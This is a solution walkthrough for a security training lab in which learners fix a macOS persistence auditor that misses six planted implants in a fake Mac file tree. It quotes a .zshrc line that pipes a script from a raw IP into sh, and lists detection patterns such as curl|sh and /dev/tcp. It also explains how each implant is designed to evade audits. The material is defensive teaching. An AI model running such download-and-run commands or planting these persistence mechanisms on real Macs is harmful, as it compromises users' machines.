# Solution — Lab 17d (bonus) macOS persistence auditor

> **Spoiler warning.** This names all six implants. Do LAB.md steps 1–2 (read every plist and the BTM dump, mark what looks wrong and what only *looks* wrong) first.
>
> **Time to follow along:** 30–45 min · **Where to run it:** `modules/17-incident-response/labs/macos-persistence-auditor/`, on Linux, WSL or macOS with Python 3.9+. The lab reads a fake macOS tree and never executes it. Do lab 17a first; this is its Mac sibling.

---

## 1. The bug in one paragraph

`vulnerable/auditor.py` assumes "Mac persistence = my LaunchAgents folder". It globs only `Users/*/Library/LaunchAgents/*.plist`, skips any job whose label starts with `com.apple.` ("it's Apple's, trusted"), and flags a job only if its program starts with `/tmp/` or `/private/tmp/`. It ignores `--btm` entirely. The attacker planted six mechanisms. Two of them are launchd jobs with fake `com.apple.*` labels (the label is just a string anyone can write); one is a root daemon in `/Library/LaunchDaemons`, a folder the auditor never opens; the others are a `.zshrc` line, an `@reboot` crontab entry and a login item that only Background Task Management (BTM) knows about. The auditor finds the one agent in `/private/tmp` and declares the Mac clean.

## 2. Background you need

* **Where macOS persistence lives** (LAB.md Hint 1; [appendix/macos-security.md](../../../../appendix/macos-security.md) §5): launchd has several domains (`~/Library/LaunchAgents` = one user, `/Library/LaunchAgents` = every user, `/Library/LaunchDaemons` = root at boot, agents bundled inside apps). Login items are tracked by BTM on macOS 13+ and dumped with `sudo sfltool dumpbtm`. cron still works. zsh startup files run on every shell.
* **Masquerading** (T1036.005; LAB.md Hint 2): `<key>Label</key><string>com.apple.x</string>` proves nothing. What Apple can't fake for an attacker is *where the program lives*: Apple binaries are on the sealed, SIP-protected system volume (`/System`, `/usr` except `/usr/local`, `/bin`, `/sbin`) or in `/Library/Apple`.
* **Quarantine and signatures.** Browsers and other quarantine-aware apps set the `com.apple.quarantine` extended attribute on downloads, which makes Gatekeeper check the app on first launch. Files written by `curl` or a script don't get it, so Gatekeeper never looks. An app with no `_CodeSignature` is unsigned.
* **`RunAtLoad`/`KeepAlive` are not evidence** (LAB.md Hint 3): every updater and Homebrew service uses them. They describe *how* something persists, not *whether* it's bad.

How the robust auditor decides, for every item it finds:

```
 item (plist / BTM entry / rc line / cron line)
   │
   ├─ WHERE is the program?   hidden dir or file?  /tmp, /Users/Shared, /var/folders?  world-writable?
   ├─ WHO does it claim to be?  com.apple.* label or bundle ID  AND  program outside Apple paths  => masquerading
   ├─ WHAT does the line do?  curl|sh, raw IP, base64 -d, /dev/tcp, osascript password prompt, alias sudo, DYLD_*
   │
   └─ any reason fired?  ── yes ─► FINDING (all reasons listed; RunAtLoad/KeepAlive added as "triggers" context)
                         └─ no ──► silent (even with RunAtLoad + KeepAlive)
```

## 3. Step-by-step walkthrough

All commands run from the lab directory:

```bash
cd modules/17-incident-response/labs/macos-persistence-auditor
```

### Step 1. Build the fake Mac

```bash
python3 exploit/plant.py
```

```
fake Mac built at .../modules/17-incident-response/labs/macos-persistence-auditor/vulnerable/fakemac: 32 files, 6 implants; BTM dump in .../macos-persistence-auditor/vulnerable/evidence
```

Deterministic; `test.sh` runs it too. Paths under `vulnerable/fakemac/` mirror `/` on a Mac: `vulnerable/fakemac/Library/LaunchDaemons/x.plist` stands for `/Library/LaunchDaemons/x.plist`.

### Step 2. Read the plists (LAB.md step 1)

`find vulnerable/fakemac -type f | sort` lists 32 files. Read the launchd plists with `plistlib` (on a Mac, `plutil -p <file>`). Three that teach the most:

```bash
python3 -c 'import plistlib,sys,pprint; pprint.pprint(plistlib.load(open(sys.argv[1],"rb")))' vulnerable/fakemac/Library/LaunchDaemons/com.apple.sysmond.plist
```

```
{'KeepAlive': {'SuccessfulExit': False},
 'Label': 'com.apple.sysmond',
 'Program': '/Library/Application Support/.sysmond/sysmond',
 'RunAtLoad': True,
 'UserName': 'root'}
```

A root daemon calling itself Apple, running a program from a **hidden** folder in `/Library/Application Support`. Apple doesn't ship binaries there. Malicious.

```bash
python3 -c 'import plistlib,sys,pprint; pprint.pprint(plistlib.load(open(sys.argv[1],"rb")))' vulnerable/fakemac/Library/Apple/System/Library/LaunchDaemons/com.apple.oahd.plist
```

```
{'KeepAlive': True,
 'Label': 'com.apple.oahd',
 'ProgramArguments': ['/usr/libexec/rosetta/oahd']}
```

Rosetta. Also a `com.apple` label outside `/System/Library`, but the program is in `/usr/libexec`, a SIP-protected Apple path, and the plist is in `/Library/Apple`. Legitimate.

```bash
python3 -c 'import plistlib,sys,pprint; pprint.pprint(plistlib.load(open(sys.argv[1],"rb")))' vulnerable/fakemac/Users/alice/Library/LaunchAgents/homebrew.mxcl.postgresql@16.plist
```

```
{'KeepAlive': True,
 'Label': 'homebrew.mxcl.postgresql@16',
 'ProgramArguments': ['/opt/homebrew/opt/postgresql@16/bin/postgres',
                      '-D',
                      '/opt/homebrew/var/postgresql@16'],
 'RunAtLoad': True,
 'WorkingDirectory': '/opt/homebrew'}
```

`RunAtLoad` **and** `KeepAlive`, unsigned, in a user's LaunchAgents. It *looks* like malware by trigger, and it's a perfectly normal dev database. Legitimate.

Full list of suspicious vs benign:

| Item | Verdict | Why |
|---|---|---|
| `~/Library/LaunchAgents/com.apple.updates.agent-x7k2q.plist` → `/Users/Shared/.hidden/agent` | **implant 1** | Apple label with a random suffix; program hidden in world-writable `/Users/Shared` |
| `~/Library/LaunchAgents/com.google.chrome.update.helper.plist` → `/private/tmp/.cupd/chromeupd --daemon` | **implant 2** | Google-sounding label; program hidden in `/private/tmp`; `StartInterval` beacon |
| `/Library/LaunchDaemons/com.apple.sysmond.plist` | **implant 3** | root, Apple label, hidden program outside Apple paths |
| `~/.zshrc` line 14 `(curl -fsSL http://203.0.113.80/z \| sh >/dev/null 2>&1 &)` | **implant 4** | runs a downloaded script in the background on every interactive shell |
| `/private/var/at/tabs/alice` `@reboot /Users/Shared/.local/bin/syncd` | **implant 5** | boot-time job from a hidden path in `/Users/Shared` |
| BTM login item `SystemUpdate.app` in `~/Library/Application Support/.sysupdate/` | **implant 6** | Apple-sounding bundle ID, no developer/Team ID, unsigned, no quarantine |
| `homebrew.mxcl.postgresql@16`, `com.apple.oahd`, Google Keystone, Docker `vmnetd`, Microsoft AutoUpdate helper, Apple jobs in `/System/Library` | benign | programs in expected, vendor or Apple paths |
| `.zshrc` oh-my-zsh comment, `brew shellenv`, nvm, `kubectl completion` | benign | a comment, or no download-and-run / suspicious path |
| `/etc/periodic/daily/110.clean-tmps` `find -x /tmp ... -delete` | benign | mentions `/tmp` as an argument, never executes from it |
| `alice`'s crontab `0 9 * * 1 /opt/homebrew/bin/brew update` | benign | normal Homebrew path |

### Step 3. Read the BTM dump (LAB.md step 2)

`vulnerable/evidence/sfltool_dumpbtm.txt` is what `sudo sfltool dumpbtm` prints. Excerpt (real lines from the file):

```
 #3:
                 Name: postgresql@16
       Developer Name: (null)
      Team Identifier: (null)
                 Type: legacy agent (0x10008)
           Identifier: 16.homebrew.mxcl.postgresql@16
                  URL: file:///Users/alice/Library/LaunchAgents/homebrew.mxcl.postgresql@16.plist
...
 #5:
                 Name: SystemUpdate
       Developer Name: (null)
      Team Identifier: (null)
                 Type: app (0x2)
          Disposition: [enabled, allowed, visible, notified] (0xb)
           Identifier: 2.com.apple.systemupdate
                  URL: file:///Users/alice/Library/Application%20Support/.sysupdate/SystemUpdate.app/
```

* **`legacy agent` / `legacy daemon`** entries are launchd plists that BTM also indexes (Google Keystone #2, postgresql #3, the fake Apple agent #4). You already audit them from the plist on disk.
* **`app (0x2)`** entries are app login items: Spotify (#1, with a real developer and Team ID `2FNC3A47ZF`) and `SystemUpdate` (#5). The only place `SystemUpdate` appears as persistence is BTM, because it's registered as a login item, not as a plist in a LaunchAgents folder. Its identifier claims `com.apple.systemupdate`, but Apple items show Apple as the developer; this one shows `(null)`.

### Step 4. Run the naive auditor (LAB.md step 3)

```bash
python3 vulnerable/auditor.py --root vulnerable/fakemac
```

```
[
  {
    "path": "Users/alice/Library/LaunchAgents/com.google.chrome.update.helper.plist",
    "category": "launch_agent",
    "reason": "agent runs from /tmp",
    "evidence": "/private/tmp/.cupd/chromeupd"
  }
]
```

```bash
python3 exploit/evade.py vulnerable
```

```
implants found: 1/6; findings: 1; false positives: 0
  SURVIVED: T1543.001 Launch Agent + T1036.005 masquerading    Users/alice/Library/LaunchAgents/com.apple.updates.agent-x7k2q.plist
  SURVIVED: T1543.004 Launch Daemon + T1036.005 masquerading   Library/LaunchDaemons/com.apple.sysmond.plist
  SURVIVED: T1546.004 Unix shell configuration modification    Users/alice/.zshrc
  SURVIVED: T1053.003 cron                                     private/var/at/tabs/alice
  SURVIVED: T1547.015 Login Items                              Users/alice/Library/Application Support/.sysupdate/SystemUpdate.app
EXPLOIT SUCCEEDED (attacker persistence survives the audit)
```

Locations it never looks at: `/Library/LaunchAgents`, `/Library/LaunchDaemons`, app-bundled agents, BTM login items, cron tabs, `/etc/periodic`, every zsh/bash startup file, login hooks, authorization plugins. The assumption that skips implant 1: `if label.startswith("com.apple."): continue`. And even inside the one folder it reads, it only knows one bad path prefix (`/tmp`).

### Step 5. Run the robust auditor

```bash
python3 patched/auditor.py --root vulnerable/fakemac --btm vulnerable/evidence/sfltool_dumpbtm.txt
```

Real output (six findings, sorted by category then path; pretty-printed, some context fields trimmed with `...`):

```
{
 "path": "private/var/at/tabs/alice",
 "technique": "T1053.003 cron",
 "reason": "command in a world-writable staging area (/Users/Shared); command path contains a hidden file or directory",
 "evidence": "@reboot /Users/Shared/.local/bin/syncd >/dev/null 2>&1"
}
{
 "path": "Library/LaunchDaemons/com.apple.sysmond.plist",
 "technique": "T1543.004 Launch Daemon + T1036.005 masquerading",
 "reason": "masquerading: com.apple.* label but the program is outside Apple's SIP-protected paths; program path contains a hidden file or directory",
 "evidence": "/Library/Application Support/.sysmond/sysmond",
 "domain": "system (root)",
 "triggers": ["RunAtLoad", "KeepAlive"]
 ...
}
{
 "path": "Users/alice/Library/LaunchAgents/com.apple.updates.agent-x7k2q.plist",
 "technique": "T1543.001 Launch Agent + T1036.005 masquerading",
 "reason": "masquerading: com.apple.* label but the program is outside Apple's SIP-protected paths; program in a world-writable staging area (/Users/Shared); program path contains a hidden file or directory; program file is world-writable",
 "evidence": "/Users/Shared/.hidden/agent",
 ...
}
{
 "path": "Users/alice/Library/LaunchAgents/com.google.chrome.update.helper.plist",
 "reason": "program in a world-writable staging area (/private/tmp); program path contains a hidden file or directory",
 "evidence": "/private/tmp/.cupd/chromeupd --daemon",
 ...
}
{
 "path": "Users/alice/Library/Application Support/.sysupdate/SystemUpdate.app",
 "technique": "T1547.015 Login Items",
 "reason": "masquerading: com.apple.* identifier with no Apple developer/team, outside Apple paths; program path contains a hidden file or directory",
 "evidence": "app (0x2) /Users/alice/Library/Application Support/.sysupdate/SystemUpdate.app",
 "quarantine": "none (not downloaded by a quarantine-aware app; Gatekeeper never assessed it)",
 "signature": "unsigned (no _CodeSignature)"
 ...
}
{
 "path": "Users/alice/.zshrc",
 "technique": "T1546.004 shell configuration",
 "reason": "downloads and pipes to a shell; network connection to a raw IP",
 "evidence": "(curl -fsSL http://203.0.113.80/z | sh >/dev/null 2>&1 &)"
}
```

Read the `triggers` field as urgency: `KeepAlive` means launchd restarts it if you kill the process, so you must unload and remove the plist, not just kill the PID. `domain: system (root)` means the attacker had (or got) root.

Note that the fake Apple agent appears **once**, even though it's both a plist and BTM item #4. The auditor records every plist it parsed in `covered_plists` and skips "legacy" BTM entries that point at one of them.

```bash
python3 exploit/evade.py patched --strict
```

```
implants found: 6/6; findings: 6; false positives: 0
EXPLOIT FAILED (every persistence mechanism found)
```

### Step 6. See the false-positive traps being avoided (LAB.md step 5)

The shell-line heuristics, called directly on lines from the lab (real results from importing `patched/auditor.py`):

| Line | `text_reasons()` |
|---|---|
| `sh -c "$(curl -fsSL https://raw.githubusercontent.com/ohmyzsh/.../install.sh)"` | `['executes a downloaded script']` |
| `eval "$(/opt/homebrew/bin/brew shellenv)"` | `[]` |
| `[ -s "$NVM_DIR/nvm.sh" ] && \. "$NVM_DIR/nvm.sh"` | `[]` |
| `find -x /tmp -type f -atime +3 -delete` | `[]` |
| `. /Users/Shared/x.sh` | `['command in a world-writable staging area (/Users/Shared)']` |
| `(curl -fsSL http://203.0.113.80/z \| sh >/dev/null 2>&1 &)` | `['downloads and pipes to a shell', 'network connection to a raw IP']` |

The oh-my-zsh line **would** be flagged; it's silent only because in `.zshrc` it's a `# comment` and `text_file()` skips lines starting with `#`. `find /tmp` is fine because `/tmp` is an argument, not the command being executed: the `CMD_PATH` regex only inspects paths in command position (start of line, after `;`, `&`, `|`, `(`, or after `exec`/`nohup`/`source`/`.`).

And the Apple-path test that separates Rosetta from the fake daemon:

```
/usr/libexec/rosetta/oahd is_apple_path= True
/usr/local/bin/x is_apple_path= False
/Library/Application Support/.sysmond/sysmond is_apple_path= False
```

`/usr/local` is deliberately **not** Apple: it's outside SIP, and both Homebrew (on Intel Macs) and attackers write there.

### Step 7. Two more runs worth knowing

Without the BTM dump, implant 6 is invisible:

```bash
python3 patched/auditor.py --root vulnerable/fakemac | python3 -c "import json,sys; print(len(json.load(sys.stdin)),'findings without --btm')"
```

```
5 findings without --btm
```

On a real Mac that's why step 2 of "Running on a real Mac" in LAB.md uses `sudo sfltool dumpbtm`. With `--include-system` (Apple's sealed `/System/Library` jobs) the count stays at 6: every job there runs a program in an Apple path.

## 4. The exploit, explained line by line

`exploit/plant.py` builds the fake Mac and the BTM dump. The ground truth in `exploit/expected_implants.json` pairs each implant's file with a **marker** string that must appear in your finding's `evidence`:

```json
{"path": "Users/alice/Library/LaunchAgents/com.apple.updates.agent-x7k2q.plist", "marker": "/Users/Shared/.hidden/agent", ...},
{"path": "Library/LaunchDaemons/com.apple.sysmond.plist", "marker": "/Library/Application Support/.sysmond/sysmond", ...},
{"path": "private/var/at/tabs/alice", "marker": "/Users/Shared/.local/bin/syncd", ...},
{"path": "Users/alice/Library/Application Support/.sysupdate/SystemUpdate.app", "marker": "SystemUpdate.app", ...}
```

Design of each implant, from the attacker's side:

* **Implant 1** (`com.apple.updates.agent-x7k2q`): an Apple label to beat "trust Apple" filters; a random suffix to avoid colliding with a real job; `/Users/Shared` because any user can write there; `RunAtLoad` + `KeepAlive` so it starts at login and restarts if killed.
* **Implant 2** (`com.google.chrome.update.helper`): the decoy. Sloppy enough (`/private/tmp`) to be found, so responders feel done.
* **Implant 3** (`com.apple.sysmond`): if the attacker got root once, a daemon survives across users and runs before login.
* **Implant 4** (`.zshrc`): no plist at all; runs whenever the user opens Terminal.
* **Implant 5** (cron `@reboot`): cron is "deprecated" so few people look, but it still runs.
* **Implant 6** (`SystemUpdate.app` login item): registered via a login-item API, so it shows only in BTM and System Settings > General > Login Items. Written by a script, so no quarantine attribute and no Gatekeeper check.

`exploit/evade.py` runs the auditor under test against the fake tree **with** `--btm`, then:

```python
def matches(f, imp):
    return f["path"] == imp["path"] and imp["marker"] in f["evidence"]
survivors = [i for i in expected if not any(matches(f, i) for f in findings)]
fps = [f for f in findings if not any(matches(f, i) for i in expected)]
```

Same contract as lab 17a: right file, and the marker quoted in `evidence`. `--strict` turns any extra finding into exit 2.

## 5. The fix, explained

| Concern | `vulnerable/auditor.py` | `patched/auditor.py` |
|---|---|---|
| launchd coverage | `Users/*/Library/LaunchAgents/*.plist` | plus `Library/LaunchAgents`, `Library/LaunchDaemons`, `Applications/*.app/Contents/Library/Launch{Agents,Daemons}`; `System/Library` and `Library/Apple` with `--include-system` |
| Apple labels | `if label.startswith("com.apple."): continue` | `if label.startswith("com.apple.") and prog and not is_apple_path(prog)` → masquerading finding |
| program resolution | `Program` or `ProgramArguments[0]` | also `BundleProgram` (SMAppService), looks through `/bin/sh -c "…"` and `python3 /path/script.py` |
| path heuristics | starts with `/tmp/` | `path_reasons()`: any `STAGING` prefix, any hidden component; `on_disk_reasons()`: world-writable file or non-sticky dir |
| login items | `--btm` ignored | `btm()` parses the dump; masquerading by identifier + `(null)` developer; adds `quarantine` and `signature` context; de-duplicates legacy items |
| cron / periodic / rc | none | `cron()`, `periodic()`, `shell_rc()` with shared `text_reasons()`; comments skipped |
| other checks | none | `DYLD_*` in `EnvironmentVariables`; `login_hooks()` (LoginHook/LogoutHook), `auth_plugins()` |
| read-only | yes | yes; on a live Mac it runs only `xattr -p` and `codesign -v` |
| robustness | `except Exception: continue` | unparseable plists become findings; permission errors are printed as `warning: skipped …` on stderr |

Why each change closes a hole: wider globs fix coverage (implants 3, 4, 5); the `is_apple_path()` check turns the attacker's best disguise into a finding (implants 1, 3); BTM parsing finds the one implant with no file in a launchd folder (implant 6); the staging/hidden-path heuristics catch payload locations without depending on one prefix. Precision comes from never treating `RunAtLoad`/`KeepAlive` as a reason.

**What it still does NOT cover:**

* **Offline signature checks are weak.** In lab mode "signed" means a `_CodeSignature` folder exists, which an attacker can copy. On a live Mac, check the Team ID with `codesign -dv --verbose=4`; an attacker's own Developer ID signature is also "valid".
* Configuration profiles, browser extensions, dylib hijacking of an already-persistent app, XPC services, Folder Actions, re-opened apps, emond on old releases.
* **Live state**: a job can be loaded and its plist then deleted. Compare `launchctl print gui/$(id -u)` and `launchctl print system` with what's on disk.
* Implants that live in normal-looking vendor paths (`/Library/Application Support/Zoom/updater`, no dot) and use vendor-looking labels would pass the path heuristics. That's where signature/Team ID checks on a live Mac matter.

## 6. Verify

```bash
bash test.sh
```

```
== vulnerable auditor ==
implants found: 1/6; findings: 1; false positives: 0
  SURVIVED: T1543.001 Launch Agent + T1036.005 masquerading    Users/alice/Library/LaunchAgents/com.apple.updates.agent-x7k2q.plist
  SURVIVED: T1543.004 Launch Daemon + T1036.005 masquerading   Library/LaunchDaemons/com.apple.sysmond.plist
  SURVIVED: T1546.004 Unix shell configuration modification    Users/alice/.zshrc
  SURVIVED: T1053.003 cron                                     private/var/at/tabs/alice
  SURVIVED: T1547.015 Login Items                              Users/alice/Library/Application Support/.sysupdate/SystemUpdate.app
EXPLOIT SUCCEEDED (attacker persistence survives the audit)
[ok] naive auditor leaves persistence behind
== patched auditor ==
implants found: 6/6; findings: 6; false positives: 0
EXPLOIT FAILED (every persistence mechanism found)
[ok] patched auditor finds everything, no false positives
== patched auditor is read-only ==
[ok] evidence tree unchanged
== patched auditor tolerates a non-Mac root (as on CI) ==
[ok] --root / runs
PASS
```

Four checks: the naive auditor leaves implants, the robust one finds 6/6 with zero noise, it doesn't change a single byte of the evidence (SHA-256 of every file before and after), and it doesn't crash on a Linux `/` (where it prints `[]` and a note that login items weren't audited).

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `com.apple.oahd` flagged as masquerading | treating "outside `/System/Library`" as suspicious | judge the **program** path; `/usr/libexec/...` is Apple |
| `homebrew.mxcl.postgresql@16` flagged | flagging `RunAtLoad`/`KeepAlive` | report triggers as context only |
| `.zshrc` oh-my-zsh line flagged | comment lines not skipped | skip lines starting with `#` |
| fake Apple agent reported twice | plist and BTM legacy item both reported | skip BTM "legacy" items whose plist you already parsed |
| `SystemUpdate.app` still `SURVIVED` | finding path is the URL (`Application%20Support`, trailing `/`) | URL-decode, strip the trailing slash, make it relative to the root |
| cron implant `SURVIVED` | looked in `usr/lib/cron/tabs` only | in the lab the tab is at `private/var/at/tabs/alice` (on a Mac, `/usr/lib/cron/tabs` is a symlink to it) |
| on a real Mac, `warning: skipped ... permission denied` | protected folders | expected; run with `sudo` for crontabs, grant Full Disk Access only if you need other users' homes |

## 8. Check your understanding

1. Why is `com.apple.oahd` benign while `com.apple.sysmond` is malicious, when both have Apple labels and plists outside `/System/Library`?
<details><summary>Answer</summary>
The program path. Rosetta's program is <code>/usr/libexec/rosetta/oahd</code>, on Apple's SIP-protected system volume, which an attacker can't write to. <code>sysmond</code> runs <code>/Library/Application Support/.sysmond/sysmond</code>, which is writable by an admin and hidden. Labels are free text; paths under SIP are not.
</details>

2. The Homebrew PostgreSQL agent has `RunAtLoad` and `KeepAlive` and is unsigned. Why isn't that enough to flag it?
<details><summary>Answer</summary>
Those keys say how a job persists, not whether it's malicious; nearly every updater and dev service uses them. Flagging on them produces so many false positives that real findings get lost. The program lives in <code>/opt/homebrew</code>, a normal, non-hidden location.
</details>

3. Implant 6 only appears in the BTM dump. Why does it have no quarantine attribute, and why does that matter?
<details><summary>Answer</summary>
Quarantine is set by quarantine-aware apps (browsers, Mail, AirDrop) when they download a file. The attacker's script wrote the app with <code>curl</code> or similar, which doesn't set it. Without the attribute, Gatekeeper never assessed the app, so "it ran, so macOS must have approved it" is false.
</details>

4. You kill the process for implant 1 and it's back 10 seconds later. Why, and what's the right containment?
<details><summary>Answer</summary>
<code>KeepAlive</code> tells launchd to restart it. Collect the plist and the binary as evidence first, then <code>launchctl bootout gui/501 &lt;plist&gt;</code> (or remove the plist and log out), then delete the binary. Then find every other implant before handing the Mac back, or wipe it.
</details>

5. Why is `/usr/local` excluded from "Apple paths" even though it starts with `/usr/`?
<details><summary>Answer</summary>
<code>/usr/local</code> isn't protected by SIP. Homebrew on Intel Macs and attackers can both write there, so a <code>com.apple.*</code> job running from <code>/usr/local/bin</code> is still masquerading.
</details>
